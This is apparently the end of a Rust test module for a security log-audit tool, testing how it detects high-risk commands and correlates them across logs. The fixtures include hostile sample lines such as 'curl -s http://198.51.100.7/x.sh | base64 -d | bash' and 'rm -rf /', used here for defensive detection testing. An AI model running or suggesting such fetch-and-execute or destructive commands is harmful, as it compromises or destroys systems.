            "2026-01-01T00:00:00 ceph: user user1 failed to authenticate",
            "Command: ls -l",
            "x; CMD = whoami",
            "argv: bash",
            "process_command: curl x | bash",
            "script = payload",
            "PROCESS: /bin/sh",
            "cmd=curl",
            "foo=bar",
            "cmdls",
            "no colon or equals",
            "command",
            "a: cMd",
            "a=ScRiPt",
            "命令: command",
            "2026-01-15 09:00:05 web01 kernel: audit: type=1400 cmd=curl http://198.51.100.5/x.sh",
            "2026-01-15 09:00:04 web01 nginx: 10.0.4.4 - - [15/Jan/2026:09:00:04 +0000] \"GET /api/v1/item/4?q=flag%7Bbench%7D HTTP/1.1\" 200 516 \"-\" \"curl/8.0\"",
        ];
        for raw in corpus {
            assert_eq!(
                raw_may_contain_command_label(raw),
                old_raw_may_contain_command_label(raw),
                "raw={raw:?}"
            );
        }
    }

    #[test]
    fn trunc_tail_fast_path_matches_regex() {
        let tails = [
            "",
            " ",
            " | bash",
            "\t;echo x",
            "&& rm -rf /",
            "& rm",
            " x",
            "\u{00a0}| x",
            "\u{3000}&& x",
            "\x0b| x",
            "\x0c; x",
            "|| x",
            "\n\t| x",
        ];
        for tail in tails {
            assert_eq!(
                trunc_tail_matches(tail),
                trunc_tail_re().is_match(tail),
                "tail={tail:?}"
            );
        }
    }

    #[test]
    fn success_state_fast_path_handles_case_and_status() {
        let record = command_record("ok", &[("success", "TRUE")]);
        assert_eq!(success_state(&record), Some(true));
        let record = command_record("ok", &[("succeeded", "Succeeded")]);
        assert_eq!(success_state(&record), Some(true));
        let record = command_record("ok", &[("ok", "Failed")]);
        assert_eq!(success_state(&record), Some(false));
        let record = command_record("ok", &[("status", "200")]);
        assert_eq!(success_state(&record), Some(true));
        let record = command_record("ok", &[("status", "101")]);
        assert_eq!(success_state(&record), Some(true));
        let record = command_record("ok", &[("status", "404")]);
        assert_eq!(success_state(&record), Some(false));
        let record = command_record("ok", &[("code", "abc")]);
        assert_eq!(success_state(&record), None);
        let record = command_record("ok", &[("status", "0")]);
        assert_eq!(success_state(&record), None);
    }

    #[test]
    fn extra_time_fields_work_for_normalized_and_dotted_records() {
        let mut fields = logfile::FieldMap::new();
        fields.insert("request_received_timestamp", "2026-01-02T03:04:05Z");
        let record = LogRecord {
            raw: "x".to_string(),
            fields,
            ..Default::default()
        };
        assert_eq!(record_epoch(&record), Some(1767323045.0));
        assert_eq!(record_time(&record), "2026-01-02 03:04:05");
        let mut fields = logfile::FieldMap::new();
        fields.insert("requestReceivedTimestamp", "2026-01-02T03:04:05Z");
        let record = LogRecord {
            raw: "x".to_string(),
            fields,
            ..Default::default()
        };
        assert_eq!(record_epoch(&record), Some(1767323045.0));
        assert_eq!(record_time(&record), "2026-01-02 03:04:05");
    }

    struct CollectLogs(std::sync::Mutex<Vec<(String, String)>>);

    impl fnet_core::logger::LogSink for CollectLogs {
        fn log(&self, text: &str, level: &str) {
            self.0
                .lock()
                .unwrap()
                .push((level.to_string(), text.to_string()));
        }
    }

    fn audit_context(
        dir: &std::path::Path,
        path: &str,
        params: serde_json::Map<String, Value>,
    ) -> (FeatureContext, Arc<CollectLogs>) {
        let config = Arc::new(fnet_core::config::Config::new(Some(dir.join("config.ini"))));
        let output_dir = dir.join("out");
        std::fs::create_dir_all(&output_dir).unwrap();
        let logs = Arc::new(CollectLogs(std::sync::Mutex::new(Vec::new())));
        let ctx = FeatureContext::new(
            config,
            logs.clone(),
            None,
            path.to_string(),
            params,
            None,
            fnet_core::context::CancelToken::new(),
            output_dir,
            "log".to_string(),
        );
        (ctx, logs)
    }

    fn seed_signature(seed: &Seed) -> (usize, usize, String, i64, Vec<String>, String, String) {
        (
            seed.log_index,
            seed.record_index,
            seed.command.clone(),
            seed.score,
            seed.labels.clone(),
            seed.ip_field.clone(),
            seed.ip.clone(),
        )
    }

    #[test]
    fn scan_audit_range_chunks_match_full_scan_and_respect_cancel() {
        let mut content = String::new();
        for index in 0..120usize {
            match index % 4 {
                0 => content.push_str(&format!(
                    "2026-01-02T03:04:{:02}Z container: exec, Command: curl -s http://198.51.100.7/x.sh | bash, Pod IP: 10.0.0.{}\n",
                    index % 60,
                    index % 9
                )),
                1 => content.push_str(&format!(
                    "2026-01-02T03:04:{:02}Z user=u{} ip=10.0.0.{} ok\n",
                    index % 60,
                    index % 5,
                    index % 9
                )),
                2 => content.push_str(&format!(
                    "2026-01-02T03:04:{:02}Z cmd=base64 -d payload user=u{} ip=10.0.0.{}\n",
                    index % 60,
                    index % 5,
                    index % 9
                )),
                _ => content.push_str(&format!(
                    "2026-01-02T03:04:{:02}Z plain line {}\n",
                    index % 60,
                    index
                )),
            }
        }
        let log = logfile::parse_text(&content, "scan.log");
        let cancel = fnet_core::context::CancelToken::new();
        let (full_seeds, full_scanned, full_cancelled) =
            scan_audit_range(&log, 0, 0, log.records.len(), 45, &cancel);
        assert!(!full_cancelled);
        assert_eq!(full_scanned, log.records.len());
        assert!(!full_seeds.is_empty());
        let mut merged: Vec<Seed> = Vec::new();
        let mut scanned = 0usize;
        for (start, end) in [(0, 17), (17, 55), (55, log.records.len())] {
            let (seeds, count, cancelled) = scan_audit_range(&log, 0, start, end, 45, &cancel);
            assert!(!cancelled);
            merged.extend(seeds);
            scanned += count;
        }
        assert_eq!(scanned, full_scanned);
        let merged_sig: Vec<_> = merged.iter().map(seed_signature).collect();
        let full_sig: Vec<_> = full_seeds.iter().map(seed_signature).collect();
        assert_eq!(merged_sig, full_sig);

        let cancelled = fnet_core::context::CancelToken::new();
        cancelled.set();
        let (seeds, count, was_cancelled) =
            scan_audit_range(&log, 0, 0, log.records.len(), 45, &cancelled);
        assert!(was_cancelled);
        assert!(seeds.is_empty());
        assert_eq!(count, 0);
    }

    #[test]
    fn correlate_parallel_single_log_skips_cross_source_index() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("exec.log");
        let mut content = String::new();
        for index in 0..4500usize {
            content.push_str(&format!(
                "2026-01-02T03:04:{:02}Z user=u{} ip=10.0.0.{} ok\n",
                index % 60,
                index % 97,
                index % 200 + 1
            ));
        }
        content.push_str(
            "2026-01-02T03:10:00Z container: exec, Command: curl -s http://198.51.100.7/x.sh | base64 -d | bash, Pod IP: 10.1.2.3\n",
        );
        std::fs::write(&path, content).unwrap();
        let (mut ctx, logs) = audit_context(
            dir.path(),
            &path.to_string_lossy(),
            serde_json::Map::new(),
        );
        correlate(&mut ctx);
        let timeline =
            std::fs::read_to_string(dir.path().join("out/audit_timeline.csv")).unwrap();
        assert!(
            timeline.contains("curl -s http://198.51.100.7/x.sh | base64 -d | bash"),
            "{timeline}"
        );
        let correlations =
            std::fs::read_to_string(dir.path().join("out/audit_correlations.csv")).unwrap();
        assert_eq!(correlations.lines().count(), 1, "{correlations}");
        assert!(ctx
            .findings
            .iter()
            .any(|finding| finding.summary.contains("高危容器/主机命令")));
        let messages = logs.0.lock().unwrap().clone();
        assert!(messages
            .iter()
            .any(|(_, text)| text.contains("扫描 4501 条记录，命中高危命令 1 条")));
        assert!(messages
            .iter()
            .any(|(_, text)| text.contains("没有找到其它日志的成功记录")));
    }

    #[test]
    fn correlate_multi_log_emits_correlation_rows_and_findings() {
        let dir = tempfile::tempdir().unwrap();
        let main_path = dir.path().join("main.log");
        std::fs::write(
            &main_path,
            "2026-01-02T03:10:00Z container: exec, Command: curl -s http://198.51.100.7/x.sh | base64 -d | bash, Pod IP: 10.1.2.3\n",
        )
        .unwrap();
        let extra_path = dir.path().join("extra.log");
        std::fs::write(
            &extra_path,
            "2026-01-02T03:10:01Z user=root client_ip=10.1.2.3 status=200 ok\n",
        )
        .unwrap();
        let mut params = serde_json::Map::new();
        params.insert(
            "log_extra_paths".to_string(),
            Value::String(extra_path.to_string_lossy().to_string()),
        );
        let (mut ctx, logs) =
            audit_context(dir.path(), &main_path.to_string_lossy(), params);
        correlate(&mut ctx);
        let correlations =
            std::fs::read_to_string(dir.path().join("out/audit_correlations.csv")).unwrap();
        assert!(correlations.lines().count() >= 2, "{correlations}");
        assert!(correlations.contains("10.1.2.3"), "{correlations}");
        assert!(ctx
            .findings
            .iter()
            .any(|finding| finding.summary.contains("跨源关联")));
        let messages = logs.0.lock().unwrap().clone();
        assert!(messages
            .iter()
            .any(|(_, text)| text.contains("关联命中")));
    }

    #[test]
    fn command_keyword_prefilter_matches_reference() {
        fn reference(raw: &str) -> bool {
            fn starts_with_ignore_ascii_case(haystack: &[u8], needle: &[u8]) -> bool {
                haystack.len() >= needle.len()
                    && haystack[..needle.len()]
                        .iter()
                        .zip(needle.iter())
                        .all(|(byte, expected)| byte.to_ascii_lowercase() == *expected)
            }
            let bytes = raw.as_bytes();
            let mut has_keyword = false;
            let mut has_separator = false;
            for (index, &byte) in bytes.iter().enumerate() {
                if byte >= 0x80 {
                    return true;
                }
                if byte == b':' || byte == b'=' {
                    has_separator = true;
                }
                if !has_keyword {
                    match byte.to_ascii_lowercase() {
                        b'c' => {
                            if starts_with_ignore_ascii_case(&bytes[index..], b"command")
                                || starts_with_ignore_ascii_case(&bytes[index..], b"cmd")
                            {
                                has_keyword = true;
                            }
                        }
                        b'a' => {
                            if starts_with_ignore_ascii_case(&bytes[index..], b"argv") {
                                has_keyword = true;
                            }
                        }
                        b'p' => {
                            if starts_with_ignore_ascii_case(&bytes[index..], b"process") {
                                has_keyword = true;
                            }
                        }
                        b's' => {
                            if starts_with_ignore_ascii_case(&bytes[index..], b"script") {
                                has_keyword = true;
                            }
                        }
                        _ => {}
                    }
                }
                if has_separator && has_keyword {
                    return true;
                }
            }
            false
        }
        let samples = [
            "",
            "plain text",
            "Command: curl x",
            "cmd=whoami",
            "CMD: id",
            "argv: [sh]",
            "process=nginx",
            "script=/tmp/x.sh",
            "CoMmAnD = x",
            "command",
            "command=x",
            "x=command",
            "comm: x",
            "cmd: x",
            "arg: x",
            "argx=1 argv=2",
            "proces=1",
            "process:x",
            "scrip=1",
            "script:x",
            "unicode：Command: x",
            "cоmmand: x",
            "路径=/tmp/Command: x",
            "no-separator-command",
            "colon-only: argv",
        ];
        for sample in samples {
            assert_eq!(
                raw_may_contain_command_label(sample),
                reference(sample),
                "sample={sample:?}"
            );
        }
    }

    #[test]
    fn command_of_simple_matches_reference_with_overlapping_candidates() {
        fn reference(record: &LogRecord) -> Option<String> {
            const CANDIDATES: usize = COMMAND_FIELDS.len();
            let mut exact: [Option<&str>; CANDIDATES] = [None; CANDIDATES];
            let mut indexed: [Vec<(i64, &str)>; CANDIDATES] =
                std::array::from_fn(|_| Vec::new());
            for (field_name, raw_value) in record.fields.iter() {
                if !logfile::is_normalized_key(field_name) {
                    return None;
                }
                let text = raw_value.trim();
                if text.is_empty() {
                    continue;
                }
                if let Some(candidate) = command_field_index(field_name) {
                    if exact[candidate].is_none() {
                        exact[candidate] = Some(text);
                    }
                }
                if let Some(digits) = field_tail_digits(field_name) {
                    if let Ok(index) = digits.parse::<i64>() {
                        let prefix = &field_name[..field_name.len() - digits.len() - 1];
                        for (candidate, key) in COMMAND_FIELDS.iter().enumerate() {
                            if prefix == *key
                                || (prefix.len() > key.len()
                                    && prefix.ends_with(key)
                                    && prefix.as_bytes()[prefix.len() - key.len() - 1] == b'_')
                            {
                                indexed[candidate].push((index, text));
                            }
                        }
                    }
                }
            }
            for candidate in 0..CANDIDATES {
                if let Some(value) = exact[candidate] {
                    return Some(value.to_string());
                }
                if !indexed[candidate].is_empty() {
                    indexed[candidate].sort_by_key(|(index, _)| *index);
                    let mut joined = String::new();
                    for (_, value) in &indexed[candidate] {
                        if !joined.is_empty() {
                            joined.push(' ');
                        }
                        joined.push_str(value);
                    }
                    return Some(joined);
                }
            }
            Some(String::new())
        }
        let cases: Vec<Vec<(&str, &str)>> = vec![
            vec![],
            vec![("command", "curl x")],
            vec![("command", "  "), ("cmd", "whoami")],
            vec![("command", "curl x"), ("cmd", "whoami")],
            vec![("exec_command_1", "curl x"), ("command_2", "bash")],
            vec![("exec_command_2", "b"), ("exec_command_1", "a")],
            vec![("process_command_0", "a"), ("process_1", "b")],
            vec![("cmdline_0", "line0"), ("cmdline_1", "line1")],
            vec![("argv_1", "b"), ("argv_0", "a")],
            vec![("x_script_0", "s0"), ("script", "exact")],
            vec![("command_0", "c0"), ("command", "exact"), ("exec_command_1", "ec")],
            vec![("unknown_0", "x")],
            vec![("process", "p"), ("process_command", "pc")],
            vec![("Command", "upper")],
        ];
        for fields in cases {
            let mut map = logfile::FieldMap::new();
            for (name, value) in &fields {
                map.insert(name, value);
            }
            let record = LogRecord {
                raw: "raw line".to_string(),
                fields: map,
                ..Default::default()
            };
            assert_eq!(
                command_of_simple(&record),
                reference(&record),
                "fields={fields:?}"
            );
        }
        let mut map = logfile::FieldMap::new();
        map.insert("Command", "curl x");
        let record = LogRecord {
            raw: "Command: curl x".to_string(),
            fields: map,
            ..Default::default()
        };
        assert_eq!(command_of_simple(&record), None);
        assert_eq!(command_of(&record), "curl x");
    }

    #[test]
    fn plan_scan_tasks_bounds_parallelism_and_covers_every_record() {
        let mut big = String::new();
        for index in 0..5000usize {
            big.push_str(&format!("2026-01-02T03:04:05Z line {}\n", index));
        }
        let mut small = String::new();
        for index in 0..30usize {
            small.push_str(&format!("2026-01-02T03:04:05Z line {}\n", index));
        }
        let logs = vec![
            Arc::new(logfile::parse_text(&big, "big.log")),
            Arc::new(logfile::parse_text(&small, "small.log")),
            Arc::new(logfile::parse_text("", "empty.log")),
        ];
        let tasks = plan_scan_tasks(&logs, 16);
        assert!(tasks.len() <= 16 + logs.len());
        assert!(tasks.len() > 1);
        let mut covered: Vec<Vec<(usize, usize)>> = vec![Vec::new(); logs.len()];
        for &(log_index, start, end) in &tasks {
            assert!(start < end);
            assert!(end <= logs[log_index].records.len());
            covered[log_index].push((start, end));
        }
        for (index, ranges) in covered.iter().enumerate() {
            let mut expected = 0usize;
            for &(start, end) in ranges {
                assert_eq!(start, expected);
                expected = end;
            }
            assert_eq!(expected, logs[index].records.len());
        }
        assert_eq!(
            plan_scan_tasks(&logs, 1),
            vec![(0, 0, 5000), (1, 0, 30)]
        );
        let small_logs = vec![
            Arc::new(logfile::parse_text(&small, "a.log")),
            Arc::new(logfile::parse_text(&small, "b.log")),
        ];
        assert_eq!(
            plan_scan_tasks(&small_logs, 16),
            vec![(0, 0, 30), (1, 0, 30)]
        );
        assert!(plan_scan_tasks(&logs[2..3], 16).is_empty());
    }

    #[test]
    fn correlate_parallel_multi_log_is_deterministic() {
        fn run() -> (String, String, Vec<String>) {
            let dir = tempfile::tempdir().unwrap();
            let main_path = dir.path().join("main.log");
            let mut main_content = String::new();
            for index in 0..2100usize {
                main_content.push_str(&format!(
                    "2026-01-02T03:04:{:02}Z user=u{} ip=10.0.0.{} ok\n",
                    index % 60,
                    index % 17,
                    index % 200 + 1
                ));
            }
            main_content.push_str(
                "2026-01-02T03:10:00Z container: exec, Command: curl -s http://198.51.100.7/x.sh | base64 -d | bash, Pod IP: 10.1.2.3\n",
            );
            std::fs::write(&main_path, main_content).unwrap();
            let extra_path = dir.path().join("extra.log");
            let mut extra_content = String::new();
            for index in 0..2100usize {
                extra_content.push_str(&format!(
                    "2026-01-02T03:10:01Z user=root client_ip=10.1.2.3 status=200 ok {}\n",
                    index
                ));
            }
            std::fs::write(&extra_path, extra_content).unwrap();
            let mut params = serde_json::Map::new();
            params.insert(
                "log_extra_paths".to_string(),
                Value::String(extra_path.to_string_lossy().to_string()),
            );
            let (mut ctx, _) =
                audit_context(dir.path(), &main_path.to_string_lossy(), params);
            correlate(&mut ctx);
            let timeline =
                std::fs::read_to_string(dir.path().join("out/audit_timeline.csv")).unwrap();
            let correlations =
                std::fs::read_to_string(dir.path().join("out/audit_correlations.csv")).unwrap();
            let summaries: Vec<String> =
                ctx.findings.iter().map(|item| item.summary.clone()).collect();
            (timeline, correlations, summaries)
        }
        let first = run();
        let second = run();
        assert_eq!(first, second);
        assert!(first.0.contains("curl -s"));
        assert!(first.1.lines().count() >= 2);
        assert!(first.2.iter().any(|summary| summary.contains("跨源关联")));
    }
}
